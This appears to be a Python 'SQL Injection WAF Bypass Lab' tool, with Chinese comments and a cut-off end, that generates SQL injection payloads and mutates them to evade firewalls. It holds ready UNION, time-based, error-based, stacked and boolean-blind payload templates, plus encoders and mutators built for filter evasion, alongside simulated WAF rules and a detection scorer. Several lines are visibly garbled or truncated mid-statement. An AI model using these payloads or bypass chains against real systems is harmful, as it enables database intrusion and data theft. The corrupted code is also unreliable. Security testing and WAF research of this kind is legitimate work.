#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
SQL Injection WAF Bypass Lab — sqlmap-style + P0/P1 Upgrades
=============================================================
仅用于授权测试与教育目的。

P0 升级:
  [12] 误报压制   ConfirmationStrategy + confirm_bypass()
  [10] 可重现产物 ArtifactGenerator (curl / burp / python)
  [ 4] 统计时延   TimingDetector (Mann-Whitney U / Welch t)

P1 升级:
  [ 1] Token-WAF  TokenWAF (libinjection 风格指纹)
  [ 2] AST 规范化 sqlglot.optimizer.simplify / normalize
  [ 3] 上下文画像 ContextProfiler + 上下文 payload 模板
  [ 6] 布尔盲注   BooleanProbe (差分响应分析)
"""
from __future__ import annotations

import argparse
import base64
import concurrent.futures as cf
import csv
import difflib
import html as html_lib
import json
import logging
import math
import os
import random
import re
import statistics
import string
import sys
import time
import urllib.parse
from dataclasses import asdict, dataclass, field
from typing import Any, Callable, Dict, Iterable, List, Optional, Sequence, Tuple

try:
    import sqlglot
    from sqlglot import exp, parse_one
    from sqlglot.optimizer.simplify import simplify
    try:
        from sqlglot.optimizer.normalize import normalize
        HAS_NORMALIZE = True
    except ImportError:
        HAS_NORMALIZE = False
    HAS_SQLGLOT = True
except ImportError:
    HAS_SQLGLOT = False
    HAS_NORMALIZE = False

try:
    import requests
    from requests.adapters import HTTPAdapter
    HAS_REQUESTS = True
except ImportError:
    HAS_REQUESTS = False

try:
    from scipy import stats as scipy_stats
    HAS_SCIPY = True
except ImportError:
    HAS_SCIPY = False


# ============
# Console & Logging
# ============================================================
class C:
    RESET = '\033[0m'; BOLD = '\033[1m'; DIM = '\033[2m'
    RED = '\033[91m'; GREEN = '\033[92m'; YELLOW = '\033[93m'
    BLUE = '\033[94m'; MAGENTA = '\033[95m'; CYAN = '\033[96m'; GRAY = '\033[90m'

    @classmethod
    def disable(cls):
        for k in list(vars(cls)):
            if k.isupper(): setattr(cls, k, '')


if not sys.stdout.isatty() or os.environ.get('NO_COLOR'):
    C.disable()


def banner():
    print(f"""{C.CYAN}
 ╔══════════════════════════════════════════════╗
 ║   SQLi WAF Bypass Lab  ·  sqlmap-style + P0/P1 upgraded       ║
 ║   educational use only · authorized targets only              ║
 ╚══════════════════╝{C.RESET}""")


logging.basicConfig(
    level=os.environ.get('SQLI_LAB_LOG', 'INFO'),
    format='%(asctime)s [%(levelname)s] %(message)s', datefmt='%H:%M:%S',
)
log = logging.getLogger('sqli_lab')


USER_AGENTS = [
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0 Safari/537.36',
    'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/119.0 Safari/537.36',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15) Version/17.0 Safari/605.1',
    'Mozilla/5.0 (iPhone; CPU iPhone OS 17_0) AppleWebKit/605.1 Version/17.0 Mobile/15E148',
]


# ============================================================
# 1. Encoders
# ============================================================
class Encoders:
    @staticmethod
    def url(text: str, times: int = 1) -> str:
        for _ in range(times):
            text = urllib.parse.quote(text, safe='')
        return text

    @staticmethod
    def url_full(text: str) -> str:
        return ''.join(f'%{ord(c):02X}' for c in text)

    @staticmethod
    def url_random(text: str, ratio: float = 0.5) -> str:
        return ''.join(f'%{ord(c):02X}' if random.random() < ratio else c for c in text)

    @staticmethod
    def unicode_backslash(text: str) -> str:
        return ''.join(f'\\u{ord(c):04x}' for c in text)

    @staticmethod
    def unicode_percent_u(text: str) -> str:
        return ''.join(f'%u{ord(c):04x}' for c in text)

    @staticmethod
    def html_dec(text: str) -> str:
        return ''.join(f'&#{ord(c)};' for c in text)

    @staticmethod
    def html_hex(text: str) -> str:
        return ''.join(f'&#x{ord(c):x};' for c in text)

    @staticmethod
    def hex_literal(text: str) -> str:
        return re.sub(r"'([^']*)'",
                      lambda m: '0x' + m.group(1).encode('utf-8').hex(), text)

    @staticmethod
    def char_func(text: str) -> str:
        return re.sub(r"'([^']*)'",
                      lambda m: f"CHAR({','.join(str(ord(c)) for c in m.group(1))})",
                      text)

    @staticmethod
    def concat_split(text: str) -> str:
        def repl(m):
            s = m.group(1)
            if len(s) < 2: return m.group(0)
            mid = len(s) // 2
            return f"CONCAT('{s[:mid]}','{s[mid:]}')"
        return re.sub(r"'([^']*)'", repl, text)

    @staticmethod
    def reverse_func(text: str) -> str:
        return re.sub(r"'([^']*)'",
                      lambda m: f"REVERSE('{m.group(1)[::-1]}')", text)

    @staticmethod
    def adjacent_strings(text: str) -> str:
        def repl(m):
            s = m.group(1)
            if len(s) < 2: return m.group(0)
            mid = len(s) // 2
            return f"'{s[:mid]}' '{s[mid:]}'"
        return re.sub(r"'([^']*)'", repl, text)

    @staticmethod
    def wide_byte(text: str) -> str:
        return text.replace("'", "%bf%5c'")

    @staticmethod
    def base64_wrap(text: str) -> str:
        b = base64.b64encode(text.encode()).decode()
        return f"FROM_BASE64('{b}')"

    @classmethod
    def all(cls) -> Dict[str, Callable[[str], str]]:
        return {
            'url':              cls.url,
            'url_double':       lambda s: cls.url(s, times=2),
            'url_full':         cls.url_full,
            'url_random':       cls.url_random,
            'unicode_back':     cls.unicode_backslash,
            'unicode_pct_u':    cls.unicode_percent_u,
            'html_dec':         cls.html_dec,
            'html_hex':         cls.html_hex,
            'hex_literal':      cls.hex_literal,
            'char_func':        cls.char_func,
            'concat_split':     cls.concat_split,
            'reverse_func':     cls.reverse_func,
            'adjacent_strings': cls.adjacent_strings,
            'wide_byte':        cls.wide_byte,
        }


# ============================================================
# 2. Mutators
# ============================================================
class Mutators:
    KEYWORDS = ['UNION', 'SELECT', 'FROM', 'WHERE', 'AND', 'OR', 'NOT',
                'INSERT', 'UPDATE', 'DELETE', 'INTO', 'JOIN']

    TAUTOLOGIES = ['1=1', '2=2', '1<2', "'a'='a'", "'a' LIKE 'a'",
                   '1<=>1', '1 IN (1,2)', '1 BETWEEN 0 AND 2',
                   'ISNULL(NULL)', 'EXISTS(SELECT 1)']

    FUNC_EQUIV = {
        'SUBSTR': ['SUBSTRING', 'MID'],
        'SUBSTRING': ['SUBSTR', 'MID'],
        'MID': ['SUBSTR', 'SUBSTRING'],
        'ASCII': ['ORD'],
        'ORD': ['ASCII'],
        'SLEEP': ['BENCHMARK(5000000,SHA1(1))'],
        'USER': ['CURRENT_USER', 'SESSION_USER'],
        'DATABASE': ['SCHEMA'],
        'VERSION': ['@@VERSION'],
    }

    WHITESPACE_VARIANTS = ['\t', '\n', '\v', '\f', '\r', ' ']

    @staticmethod
    def inline_comment(sql: str) -> str:
        return re.sub(r'\s+', '/**/', sql)

    @staticmethod
    def random_comment(sql: str) -> str:
        def gen(_):
            n = random.randint(1, 6)
            return '/*' + ''.join(random.choices(string.ascii_letters, k=n)) + '*/'
        return re.sub(r'\s+', gen, sql)

    @staticmethod
    def executable_comment(sql: str) -> str:
        return re.sub(r'\b(UNION|SELECT|FROM|WHERE)\b',
                      lambda m: f'/*!50000{m.group(1)}*/',
                      sql, flags=re.IGNORECASE)

    @staticmethod
    def whitespace_variants(sql: str) -> str:
        ws = Mutators.WHITESPACE_VARIANTS
        return ''.join(random.choice(ws) if c == ' ' else c for c in sql)

    @staticmethod
    def random_case(sql: str) -> str:
        return ''.join(c.upper() if c.isalpha() and random.random() < 0.5 else c.lower()
                       for c in sql)

    @staticmethod
    def parenthesize(sql: str) -> str:
        sql = re.sub(r'\bSELECT\s+(\w+)', r'SELECT(\1)', sql, flags=re.IGNORECASE)
        sql = re.sub(r'\bFROM\s+(\w+)', r'FROM(\1)', sql, flags=re.IGNORECASE)
        return sql

    @staticmethod
    def backtick_idents(sql: str) -> str:
        return re.sub(r'\b(FROM|JOIN|INTO|UPDATE)\s+(\w+)',
                      lambda m: f'{m.group(1)} `{m.group(2)}`',
                      sql, flags=re.IGNORECASE)

    @staticmethod
    def replace_tautology(sql: str) -> str:
        return re.sub(r"\b1\s*=\s*1\b|'a'\s*=\s*'aa _: random.choice(Mutators.TAUTOLOGIES), sql)

    @staticmethod
    def replace_operators(sql: str) -> str:
        sql = re.sub(r'\bAND\b', '&&', sql, flags=re.IGNORECASE)
        sql = re.sub(r'\bOR\b',  '||', sql, flags=re.IGNORECASE)
        sql = re.sub(r'\bNOT\b', '!',  sql, flags=re.IGNORECASE)
        return sql

    @staticmethod
    def replace_functions(sql: str) -> str:
        for src, alts in Mutators.FUNC_EQUIV.items():
            sql = re.sub(rf'\b{src}\b',
                         lambda _: random.choice(alts), sql, flags=re.IGNORECASE)
        return sql

    @staticmethod
    def subquery_wrap(sql: str) -> str:
        m = re.search(r'\bUNION\s+SELECT\s+(.+?)(?=\bFROM\b|$)', sql, flags=re.IGNORECASE)
        if not m: return sql
        cols = [c.strip() for c in m.group(1).split(',')]
        if len(cols) < 2: return sql
        joined = ' JOIN '.join(f'(SELECT {c})t{i}' for i, c in enumerate(cols))
        return sql[:m.start()] + f'UNION SELECT * FROM {joined} ' + sql[m.end():]

    @staticmethod
    def no_comma(sql: str) -> str:
        return re.sub(r'LIMIT\s+(\d+)\s*,\s*(\d+)',
                      r'LIMIT \2 OFFSET \1', sql, flags=re.IGNORECASE)

    @staticmethod
    def add_dummy_clause(sql: str) -> str:
        return sql + random.choice([' AND 1', ' AND TRUE', ' AND ISNULL(NULL)'])

    @staticmethod
    def to_postgres(sql: str) -> str:
        sql = re.sub(r'\bSLEEP\(([^)]+)\)', r'PG_SLEEP(\1)', sql, flags=re.IGNORECASE)
        sql = re.sub(r'@@VERSION', 'VERSION()', sql, flags=re.IGNORECASE)
        return sql

    @staticmethod
    def to_mssql(sql: str) -> str:
        sql = re.sub(r'\bSLEEP\(([^)]+)\)',
                     lambda m: f"WAITFOR DELAY '0:0:{m.group(1)}'",
                     sql, flags=re.IGNORECASE)
        return sql

    @staticmethod
    def to_oracle(sql: str) -> str:
        if 'FROM' not in sql.upper():
            sql += ' FROM DUAL'
        return sql

    @classmethod
    def all(cls) -> Dict[str, Callable[[str], str]]:
        return {
            'inline_comment': cls.inline_comment,
            'random_comment': cls.random_comment,
            'executable_comment': cls.executable_comment,
            'whitespace_variants': cls.whitespace_variants,
            'random_case': cls.random_case,
            'parenthesize': cls.parenthesize,
            'backtick_idents': cls.backtick_idents,
            'replace_tautology': cls.replace_tautology,
            'replace_operators': cls.replace_operators,
            'replace_functions': cls.replace_functions,
            'subquery_wrap': cls.subquery_wrap,
            'no_comma': cls.no_comma,
            'add_dummy_clause': cls.add_dummy_clause,
            'dialect_postgres': cls.to_postgres,
            'dialect_mssql': cls.to_mssql,
            'dialect_oracle': cls.to_oracle,
        }


# ============================================================
# 3. WAF Profiles  (含 ==== UPGRADE [P1-1]: TokenWAF ====)
# ============================================================
@dataclass
class Rule:
    name: str
    pattern: re.Pattern
    score: int = 5
    block: bool = True


class WAFProfile:
    name: str = 'base'
    decode_layers: int = 1
    threshold: int = 1
    rules: List[Rule] = []

    def decode(self, payload: str) -> str:
        for _ in range(self.decode_layers):
            try:
                d = urllib.parse.unquote(payload)
                if d == payload: break
                payload = d
            except Exception: break
        try:
            payload = html_lib.unescape(payload)
        except Exception: pass
        return payload

    def normalize(self, decoded: str) -> str:
        return decoded

    def inspect(self, payload: str) -> Tuple[bool, List[str], int]:
        decoded = self.normalize(self.decode(payload))
        hits, score = [], 0
        for r in self.rules:
            if r.pattern.search(decoded):
                hits.append(r.name); score += r.score
                if r.block:
                    return True, hits, score
        return score >= self.threshold, hits, score


def _rx(p: str) -> re.Pattern:
    return re.compile(p, re.IGNORECASE | re.DOTALL)


class BasicWAF(WAFProfile):
    name = 'basic'
    rules = [
        Rule('UNION_SELECT',  _rx(r'union\s+select')),
        Rule('OR_TAUT',       _rx(r"\bor\s+['\"]?\d+['\"]?\s*=")),
        Rule('AND_TAUT',      _rx(r"\band\s+['\"]?\d+['\"]?\s*=")),
        Rule('SLEEP',         _rx(r'\bsleep\s*\(')),
        Rule('SQL_COMMENT',   _rx(r'(--|#|/\*)')),
        Rule('INFO_SCHEMA',   _rx(r'information_schema')),
    ]


class StrictWAF(WAFProfile):
    name = 'strict'
    decode_layers = 2

    def normalize(self, decoded: str) -> str:
        decoded = re.sub(r'/\*[^!].*?\*/', ' ', decoded, flags=re.DOTALL)
        decoded = re.sub(r'\s+', ' ', decoded)
        return decoded

    rules = [
        Rule('UNION_SELECT',  _rx(r'union(\s|/\*.*?\*/)+select')),
        Rule('STACKED',       _rx(r';\s*(select|insert|update|delete|drop)')),
        Rule('OR_TAUT',       _rx(r"\bor\b.{0,12}\b\d+\s*=\s*\d+")),
        Rule('AND_TAUT',      _rx(r"\band\b.{0,12}\b\d+\s*=\s*\d+")),
        Rule('TIME_FN',       _rx(r'\b(sleep|benchmark|pg_sleep|waitfor)\b')),
        Rule('XML_FN',        _rx(r'\b(extractvalue|updatexml)\s*\(')),
        Rule('INFO_SCHEMA',   _rx(r'(information_schema|mysql\.|sys\.|pg_catalog)')),
        Rule('HEX_BLOB',      _rx(r'0x[0-9a-f]{16,}')),
        Rule('OUTFILE',       _rx(r'into\s+(out|dump)file')),
    ]


class CloudLikeWAF(WAFProfile):
    name = 'cloud_like'
    decode_layers = 3
    threshold = 8

    def normalize(self, decoded: str) -> str:
        decoded = re.sub(r'/\*[^!].*?\*/', ' ', decoded, flags=re.DOTALL)
        decoded = re.sub(r'\s+', ' ', decoded).strip()
        return decoded

    rules = [
        Rule('KW_UNION',      _rx(r'\bunion\b'),                  score=4, block=False),
        Rule('KW_SELECT',     _rx(r'\bselect\b'),                 score=2, block=False),
        Rule('UNION_SELECT',  _rx(r'union\s+select'),             score=8, block=False),
        Rule('OR_TAUT',       _rx(r"or\s+['\"]?\d+\s*=\s*\d+"),   score=6, block=False),
        Rule('AND_TAUT',      _rx(r"and\s+['\"]?\d+\s*=\s*\d+"),  score=6, block=False),
        Rule('TIME_FN',       _rx(r'\b(sleep|benchmark|pg_sleep|waitfor)\b'), score=7, block=False),
        Rule('XML_FN',        _rx(r'\b(extractvalue|updatexml)\s*\('), scor   Rule('INFO_SCHEMA',   _rx(r'information_schema'),         score=6, block=False),
        Rule('STACKED',       _rx(r';\s*\w+'),                    score=4, block=False),
        Rule('HEX_BLOB',      _rx(r'0x[0-9a-f]{12,}'),            score=3, block=False),
        Rule('CHAR_FN',       _rx(r'\bchar\s*\('),                score=2, block=False),
    ]


# ==== UPGRADE [P1-1]: Token-level WAF (libinjection 风格) ====
class TokenWAF(WAFProfile):
    """
    用最小 SQL Lexer 抽 Token 序列, 再做 n-gram 指纹匹配。
    优点: 不再依赖正则边界, 能透过 /**/ 之类的形态变化看到本质 Token。
    """
    name = 'token'
    decode_layers = 3
    threshold = 1

    KW = {'UNION', 'SELECT', 'FROM', 'WHERE', 'AND', 'OR', 'INSERT',
          'UPDATE', 'DELETE', 'DROP', 'INTO', 'NULL', 'TRUE', 'FALSE',
          'LIKE', 'IN', 'EXISTS', 'BETWEEN', 'IS', 'NOT', 'JOIN', 'ON',
          'CASE', 'WHEN', 'THEN', 'ELSE', 'END', 'WAITFOR'}

    DDL = {'DROP', 'CREATE', 'ALTER', 'TRUNCATE'}

    SUSPICIOUS_FINGERPRINTS = {
        ('UNION', 'SELECT'),
        ('SELECT', 'STR'), ('SELECT', 'NUM'),
        ('OR', 'NUM', 'OP', 'NUM'), ('OR', 'STR', 'OP', 'STR'),
        ('AND', 'NUM', 'OP', 'NUM'), ('AND', 'STR', 'OP', 'STR'),
        ('OR', 'NUM'), ('AND', 'NUM'),
        ('PUNC', 'SELECT'),         # ;SELECT
        ('PUNC', 'DROP'),
        ('STR', 'OP', 'STR'),       # 'a'='a'
        ('NAME', 'OP', 'NAME'),     # x=x
        ('SELECT', 'COMMENT', 'SELECT'),
        ('UNION', 'COMMENT', 'SELECT'),
    }

    def normalize(self, decoded: str) -> str:
        # 折叠所有空白变体, 但保留注释边界 (Tokenizer 处理)
        return re.sub(r'[\xa0]+', ' ', decoded)

    def _tokenize(self, sql: str) -> List[str]:
        out, i, n = [], 0, len(sql)
        while i < n:
            c = sql[i]
            if c.isspace():
                i += 1; continue
            # 注释
            if sql[i:i+2] == '/*':
                j = sql.find('*/', i + 2)
                out.append('COMMENT')
                i = (j + 2) if j > -1 else n
                continue
            if sql[i:i+2] == '--' or c == '#':
                j = sql.find('\n', i)
                out.append('COMMENT')
                i = (j + 1) if j > -1 else n
                continue
            # 字符串
            if c in "'\"":
                q = c; j = i + 1
                while j < n:
                    if sql[j] == '\\': j += 2; continue
                    if sql[j] == q: break
                    j += 1
                out.append('STR'); i = j + 1; continue
            # 数字 / 十六进制
            if c.isdigit() or (c == '0' and i + 1 < n and sql[i+1] in 'xX'):
                j = i
                while j < n and (sql[j].isalnum() or sql[j] == '.'):
                    j += 1
                out.append('NUM'); i = j; continue
            # 标识符 / 关键字
            if c.isalpha() or c == '_':
                j d (sql[j].isalnum() or sql[j] == '_'):
                    j += 1
                w = sql[i:j].upper()
                out.append(w if w in self.KW else 'NAME')
                i = j; continue
            # 运算符
            if c in '+-*/%=<>!&|':
                out.append('OP'); i += 1; continue
            # 标点
            if c in ',;()`[]{}':
                out.append('PUNC'); i += 1; continue
            i += 1
        return out

    def inspect(self, payload: str) -> Tuple[bool, List[str], int]:
        decoded = self.normalize(self.decode(payload))
        toks = self._tokenize(decoded)
        hits = []
        for n in (2, 3, 4):
            for i in range(len(toks) - n + 1):
                fp = tuple(toks[i:i+n])
                if fp in self.SUSPICIOUS_FINGERPRINTS:
                    hits.append('/'.join(fp))
        # 单独的 DDL 危险信号
        for t in toks:
            if t in self.DDL:
                hits.append(f'DDL:{t}')
        return bool(hits), hits, len(hits)


WAF_REGISTRY: Dict[str, type] = {
    'basic':      BasicWAF,
    'strict':     StrictWAF,
    'cloud_like': CloudLikeWAF,
    'token':      TokenWAF,    # ==== UPGRADE [P1-1] ====
}


def get_waf(name: str) -> WAFProfile:
    cls = WAF_REGISTRY.get(name)
    if not cls:
        raise ValueError(f'Unknown WAF: {name}. Available: {list(WAF_REGISTRY)}')
    return cls()


# ============================================================
# 4. AST Analyzer  (==== UPGRADE [P1-2]: AST 规范化 ====)
# ==========
@dataclass
class ASTReport:
    parseable: bool = False
    dialect_used: Optional[str] = None
    has_union: bool = False
    has_subquery: bool = False
    has_stacked: bool = False
    tautology_in_where: bool = False
    dangerous_funcs: List[str] = field(default_factory=list)
    suspicious_tables: List[str] = field(default_factory=list)
    has_hex_blob: bool = False
    has_into_outfile: bool = False
    comment_count: int = 0
    error: Optional[str] = None
    threat_score: int = 0
    classification: str = 'unknown'
    normalized_sql: Optional[str] = None   # 规范化后的 SQL


class ASTAnalyzer:
    DANGEROUS_FUNCS = {
        'SLEEP', 'BENCHMARK', 'PG_SLEEP', 'WAITFOR', 'GET_LOCK',
        'LOAD_FILE', 'EXTRACTVALUE', 'UPDATEXML', 'EXP', 'FLOOR',
        'USER', 'CURRENT_USER', 'SESSION_USER', 'SYSTEM_USER',
        'VERSION', 'DATABASE', 'SCHEMA',
    }
    TIME_FUNCS = {'SLEEP', 'BENCHMARK', 'PG_SLEEP', 'WAITFOR', 'GET_LOCK'}
    ERR_FUNCS = {'EXTRACTVALUE', 'UPDATEXML', 'EXP', 'FLOOR'}
    INFO_FUNCS = {'USER', 'CURRENT_USER', 'VERSION', 'DATABASE', 'SCHEMA'}
    SYSTEM_TABLES = {
        'information_schema', 'mysql.user', 'pg_catalog', 'pg_user',
        'sys.x$', 'sys.databases', 'sysobjects',
    }

    def __init__(self, dialects: Sequence[str] = ('mysql', 'postgres', 'mssql', 'oracle'),
                 use_normalize: bool = True):
        self.dialects = list(dialects)
        self.use_normalize = use_normalize

    @staticmethod
    def _full_decode(sql: str) -> str:
        prev, cur = None, sql
        for _ in range(5):
            prev, cur = cur, urllib.parse.unquote(cur)
            if prev == cur: break
        try: cur = html_lib.unescape(cur)
        except Exception: pass
        return cur

    def analyze(self, sql: str) -> ASTReport:
        rep = ASTReport()
        if not HAS_SQLGLOT:
            rep.error = 'sqlglot not installed'; return rep

        decoded = self._full_decode(sql)
        rep.comment_count = len(re.findall(r'/\*.*?\*/', decoded, re.DOTALL))
        rep.has_hex_blob = bool(re.search(r'0x[0-9a-f]{12,}', decoded, re.IGNORECASE))
        rep.has_into_outfile = bool(re.search(r'into\s+(out|dump)file', decoded, re.IGNORECASE))
        rep.has_stacked = bool(re.search(r';\s*[A-Za-z]', decoded))
        for tbl in self.SYSTEM_TABLES:
            if tbl.lower() in decoded.lower():
                rep.suspicious_tables.append(tbl)

        candidates = self._candidates(decoded)
        tree = None
        for cand, dialect in candidates:
            try:
                tree = parse_one(cand, dialect=dialect)
                if tree is not None:
                    rep.dialect_used = dialect
                    break
            except Exception as e:
                rep.error = str(e)[:160]
        if tree is None:
            self._score(rep); return rep

        # ==== UPGRADE [P1-2]: AST 规范化 ====
        # 把 EXISTS(SELECT 1) / 1 IN (1) / 'a' LIKE 'a' 等等价真值规约为 TRUE,
        # 让 tautology 检测能识别更多变体。
        if self.use_normalize:
            try:
                tree = simplify(tree)
            except Exception as e:
                log.debug('simplify failed: %s', e)
            if HAS_NORMALIZE:
                try:
                    tree = normalize(tree)
                except Exception as e:
                    log.debug('normalize failed: %s', e)
        try:
            rep.normalized_sql = tree.sql(dialect=rep.dialect_used)
        except Exception:
            pass

        rep.parseable = True
        if list(tree.find_all(exp.Union)):       rep.has_union = True
        if list(tree.find_all(exp.Subquery)):    rep.has_subquery = True

        funcs_found = set()
        for node in tree.walk():
            n = node[0] if isinstance(node, tuple) else node
            try: fname = (n.sql_name() if hasattr(n, 'sql_name') else '').upper()
            except Exception: fname = ''
            if fname and fname in self.DANGEROUS_FUNCS:
                funcs_found.add(fname)
            if isinstance(n, exp.Anonymous):
                fname2 = (str(n.this) if n.this else '').upper()
                if fname2 in self.DANGEROUS_FUNCS:
                    funcs_found.add(fname2)
        rep.dangerous_funcs = sorted(funcs_found)

        for w in tree.find_all(exp.Where):
            if self._has_tautology(w):
                rep.tautology_in_where = True; break

        # 顶层就是 Boolean(True) 也算 tautology (规范化后)
        if isinstance(tree, exp.Boolean) and tree.this is True:
            rep.tautology_in_where = True

        self._score(rep)
        return rep

    def _candidates(self, decoded: str) -> List[Tuple[str, str]]:
        forms = [decoded]
        if not re.match(r'^\s*(select|insert|update|delete|union|with)',
                        decoded, re.IGNORECASE):
            forms.append(f'SELECT * FROM t WHERE id={decoded}')
            forms.append(f"SELECT * FROM t WHERE id=1 {decoded}")
        return [(f, d) for d in self.dialects for f in forms]

    def _has_tautology(self, node) -> bool:
        # 规范化后的 TRUE 字面量
        for b in node.find_all(exp.Boolean):
            if b.this is True:
                return True
        for cmp_node in node.find_all((exp.EQ, exp.NEQ, exp.NullSafeEQ, exp.Like)):
            l, r = cmp_node.left, cmp_node.right
            if isinstance(l, exp.Literal) and isinstance(r, exp.Literal):
                if str(l.this) == str(r.this):
                    return True
        for or_node in node.find_all(exp.Or):
            for child in (or_node.left, or_node.right):
                if isinstance(child, exp.Literal):
                    return True
                if isinstance(child, exp.Boolean) and child.this is True:
                    return True
        return False

    @staticmethod
    def _score(r: ASTReport):
        s = 0
        if r.has_union: s += 25
        if r.has_subquery: s += 5
        if r.has_stacked: s += 15
        if r.tautology_in_where: s += 25
        if r.has_into_outfile: s += 30
        if r.has_hex_blob: s += 5
        if r.suspicious_tables: s += 15
        for f in r.dangerous_funcs:
            if f in ASTAnalyzer.TIME_FUNCS: s += 20
            elif f in ASTAnalyzer.ERR_FUNCS: s += 15
            elif f in ASTAnalyzer.INFO_FUNCS: s += 10
            else: s += 5
        if r.comment_count > 2: s += 5
        s = min(s, 100)
        r.threat_score = s
        if s >= 60: r.classification = 'sqli-high'
        elif s >= 30: r.classification = 'sqli-mid'
        elif s >= 10: r.classification = 'sqli-low'
        else: r.classification = 'benign'


# ============================================================
# 5. ==== UPGRADE [P1-3]: Context Profiler ====
# ============================================================
@dataclass
class InjectionContext:
    """对原始参数值的画像, 用于选择合适的 payload 模板"""
    type: str = 'unknown'        # numeric/string/uuid/jwt/email/base64/json/hex/empty
    quote: str = ''              # ' / " / `` / 空
    is_negative: bool = False
    around: str = 'where_clause' # where_clause / order_by / limit / insert_value
    raw: str = ''


class ContextProfiler:
    UUID_RX = re.compile(r'^[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}$', re.I)
    JWT_RX = re.compile(r'^eyJ[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]+$')
    EMAIL_RX = re.compile(r'^[^@\s]+@[^@\s]+\.[^@\s]+$')
    BASE64_RX = re.compile(r'^[A-Za-z0-9+/]{8,}={0,2}$')
    HEX_RX = re.compile(r'^(0x)?[0-9a-fA-F]{8,}$')
    NUMERIC_RX = re.compile(r'^-?\d+(\.\d+)?$')

    def profile(self, value: str, param_name: str = '') -> InjectionContext:
        ctx = InjectionContext(raw=value or '')
        if not value:
            ctx.type = 'empty'; return ctx
        v = value.strip()
        if self.NUMERIC_RX.match(v):
            ctx.type = 'numeric'; ctx.is_negative = v.startswith('-'); return ctx
        if self.UUID_RX.match(v): ctx.type = 'uuid'; ctx.quote = "'"; return ctx
        if self.JWT_RX.match(v):  ctx.type = 'jwt'; return ctx
        if self.EMAIL_RX.match(v):ctx.type = 'email'; ctx.quote = "'"; return ctx
        if self.HEX_RX.match(v):  ctx.type = 'hex'; return ctx
        if self.BASE64_RX.match(v) and len(v) >= 12:
            ctx.type = 'base64'; return ctx
        if v.startswith('{') or v.startswith('['):
            try: json.loads(v); ctx.type = 'json'; return ctx
            except Exception: pass

        # 参数名启发: limit/offset/page → 数字上下文
        pn = (param_name or '').lower()
        if pn in {'limit', 'offset', 'page', 'size', 'count'}:
            ctx.type = 'numeric'; return ctx
        if pn in {'sort', 'order', 'orderby'}:
            ctx.type = 'string'; ctx.around = 'order_by'; return ctx

        ctx.type = 'string'; ctx.quote = "'"
        return ctx


# 上下文相关 payload 模板 (插入 {Q} = 闭合引号占位符)
CONTEXT_PAYLOADS: Dict[str, List[str]] = {
    'numeric': [
        "1 OR 1=1",
        "1 AND 1=1",
        "1 UNION SELECT user(),version(),3",
        "1 AND SLEEP(2)",
        "1 AND (SELECT EXTRACTVALUE(1,CONCAT(0x7e,user())))",
        "1; SELECT pg_sleep(2)--",
    ],
    'string': [
        "{Q} OR {Q}1{Q}={Q}1",
        "{Q} OR 1=1-- ",
        "{Q} UNION SELECT user(),version()-- ",
        "{Q} AND SLEEP(2)-- ",
        "{Q} AND (SELECT EXTRACTVALUE(1,CONCAT(0x7e,user())))-- ",
        "{Q}; SELECT pg_sleep(2)-- ",
    ],
    'uuid': [
        "00000000-0000-0000-0000-000000000000{Q} OR {Q}1{Q}={Q}1",
        "00000000-0000-0000-0000-000000000000{Q} UNION SELECT user(),version()-- ",
    ],
    'email': [
        "a@a.com{Q} OR {Q}1{Q}={Q}1",
        "a@a.com{Q} UNION SELECT user(),version()-- ",
    ],
    'order_by': [
        "1,(SELECT IF(1=1,SLEEP(2),0))",
        "(CASE WHEN (1=1) THEN id ELSE name END)",
        "1,SLEEP(2)",
    ],
    'json':    ["1 OR 1=1", "1 AND SLEEP(2)"],
    'hex':     ["0x31 OR 0x31=0x31"],
    'base64':  ["1' OR '1'='1"],   # 大多 base64 解出来还是 string
    'jwt':     ["abc.def.ghi' OR '1'='1"],
    'empty':   ["1 OR 1=1", "' OR '1'='1"],
    'unknown': ["1 OR 1=1", "' OR '1'='1", "1 UNION SELECT user(),version()"],
}


def build_context_payloads(ctx: InjectionContext) -> List[str]:
    tpl_key = ctx.around if ctx.around != 'where_clause' else ctx.type
    templates = CONTEXT_PAYLOADS.get(tpl_key) or CONTEXT_PAYLOADS['unknown']
    quote = ctx.quote or "'"
    out = []
    for t in templates:
        out.append(t.replace('{Q}', quote))
    return out


# 布尔盲注差分对
BOOLEAN_PAIRS_NUMERIC = [
    ("1 AND 1=1", "1 AND 1=2"),
    ("1 AND (SELECT 1)=1", "1 AND (SELECT 1)=2"),
]
BOOLEAN_PAIRS_STRING = [
    ("{Q} AND {Q}1{Q}={Q}1-- ", "{Q} AND {Q}1{Q}={Q}2-- "),
    ("{Q} OR {Q}a{Q}={Q}a-- ", "{Q} OR {Q}a{Q}={Q}b-- "),
]


def build_boolean_pairs(ctx: InjectionContext) -> List[Tuple[str, str]]:
    if ctx.type == 'numeric':
        return BOOLEAN_PAIRS_NUMERIC
    q = ctx.quote or "'"
    return [(t.replace('{Q}', q), f.replace('{Q}', q)) for t, f in BOOLEAN_PAIRS_STRING]


# ============================================================
# 6. Payload Generator
# ============================================================
@dataclass
class Recipe:
    steps: List[str]
    payload: str
    label: str = ''


class PayloadGenerator:
    def __init__(self):
        self.mutators = Mutators.all()
        self.encoders = Encoders.all()
        self.all_ops = {**self.mutators, **self.encoders}

    def single(self, base: str) -> List[Recipe]:
        out = [Recipe([], base, 'original')]
        for name, fn in self.all_ops.items():
            try: out.append(Recipe([name], fn(base), name))
            except Exception as e: log.debug('mutation %s failed: %s', name, e)
        return out

    def chain(self, base: str, steps: List[str]) -> Recipe:
        s = base
        for op in steps:
            fn = self.all_ops.get(op)
            if fn:
                try: s = fn(s)
                except Exception as e: log.debug('mutation %s failed: %s', op, e)
        return Recipe(list(steps), s, '+'.join(steps) or 'original')

    def random_chain(self, base: str, depth: int = 3) -> Recipe:
        ops = random.sample(list(self.all_ops), k=min(depth, len(self.all_ops)))
        return self.chain(base, ops)


# ============================================================
# 7. Local Evalua=
@dataclass
class BypassResult:
    label: str
    payload: str
    waf_name: str
    waf_blocked: bool
    waf_hits: List[str]
    waf_score: int
    ast: ASTReport
    is_bypass: bool

    def to_dict(self) -> Dict:
